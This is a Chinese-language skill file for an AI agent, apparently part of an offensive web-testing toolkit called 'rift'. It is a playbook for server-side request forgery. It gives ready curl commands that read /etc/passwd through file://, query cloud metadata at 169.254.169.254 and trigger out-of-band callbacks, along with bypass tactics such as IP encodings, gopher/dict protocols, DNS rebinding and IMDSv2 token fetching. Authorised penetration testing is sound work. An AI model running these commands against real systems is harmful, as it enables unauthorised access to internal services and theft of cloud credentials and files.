---
name: rift-ssrf
description: 服务端请求伪造：内网探测、协议利用、云元数据凭据、DNS 重绑定。目标有 URL 抓取/预览/导入/Webhook/PDF 渲染这类由服务端发请求的功能时。不用：纯客户端跳转、注入类。
metadata:
  author: wzzbl
  parent: rift-web
  tags: [rift, leaf, rift-web]
  keys: ["SSRF", "服务端请求", "gopher", "元数据", "内网探测"]
---

# rift-ssrf · 服务端请求伪造

内网探测、协议利用、云元数据凭据、DNS 重绑定。

**父技能**：`rift-web`　｜　**关键词**：SSRF、服务端请求、gopher、元数据、内网探测

## 作业四步

1. **定位** —— 先找入口：URL 类参数与"服务端取回"功能，逐项标回显 / 半盲 / 全盲。
2. **最小动作** —— 回显直接读；半盲看状态与长度；全盲上 OAST，再试 file / gopher 与云元数据。
3. **判定** —— 交入口请求 + 内网可达证据 + 读到的内容或凭据 + 协议与绕过链。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 回显形态 | 判定方式 | 下一步 |
| --- | --- | --- |
| 全回显 | 响应里出现目标内容 | 直接读内网页面 / 文件 / 元数据 |
| 半盲 | 只有状态码或长度差 | 用长度或状态做布尔位，逐字节探 |
| 全盲 | 无差异 | OAST 回连 + 时间差；再试协议外带 |
| 二手 | 结果被二次渲染（PDF/截图/转码） | 找可读取的渲染产物或注入点 |

## 最小可执行串

```json
[
  { "name": "ssrf-self",   "cmd": "curl -sS -o /dev/null -w '%{http_code} %{size_download}' 'TARGET/ENDPOINT?PARAM=http://127.0.0.1/'", "expect": "200", "why": "回环可达基线" },
  { "name": "ssrf-oast",   "cmd": "curl -sS -o /dev/null -w '%{http_code}' 'TARGET/ENDPOINT?PARAM=http://OAST_DOMAIN/x'", "expect": "200", "why": "盲 SSRF 回连" },
  { "name": "ssrf-file",   "cmd": "curl -sS 'TARGET/ENDPOINT?PARAM=file:///etc/passwd'", "expect": "root:x:0", "why": "文件协议" },
  { "name": "ssrf-meta",   "cmd": "curl -sS 'TARGET/ENDPOINT?PARAM=http://169.254.169.254/latest/meta-data/'", "expect": "ami|instance", "why": "云元数据" }
]
```

```bash
node tools/scan-runner.mjs --file scan.json --target TARGET --rate 1
```

## 判据

- `hit`：回显内容来自内网服务 / 文件 / 元数据，且换一个内部地址结果不同
- 盲 SSRF：`OAST_DOMAIN` 收到带目标的回连；DNS 与 HTTP 任一路即可
- 假点：应用自己先抓取再校验跳转、或只做了字符串匹配 —— 记录过滤规则
- 只证明"能发 DNS"不等于能读内网，影响面分开写

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 127.0.0.1 被拦 | 换写法：十进制/八进制/IPv6/短域名/重定向（见 `bypass.md`） |
| 只允许 http(s) | 试 `file:`/`gopher:`/`dict:`；PHP curl 常见可 gopher |
| 有出网白名单 | 用目标自身域名做重定向中转，或 DNS 重绑定 |
| 元数据 403 | AWS 试 IMDSv2（PUT 取 token）；Azure/GCP 加对应 Header |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `TARGET` | 目标地址或主机（fixture） |
| `ENDPOINT` | 接口路径 |
| `PARAM` | 参数名 |
| `OAST_DOMAIN` | 带外域名 |

## 引用

正文只留决策与判据；细节按需 Read，不进常驻上下文。

- `references/bypass.md`
- `references/metadata.md`

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
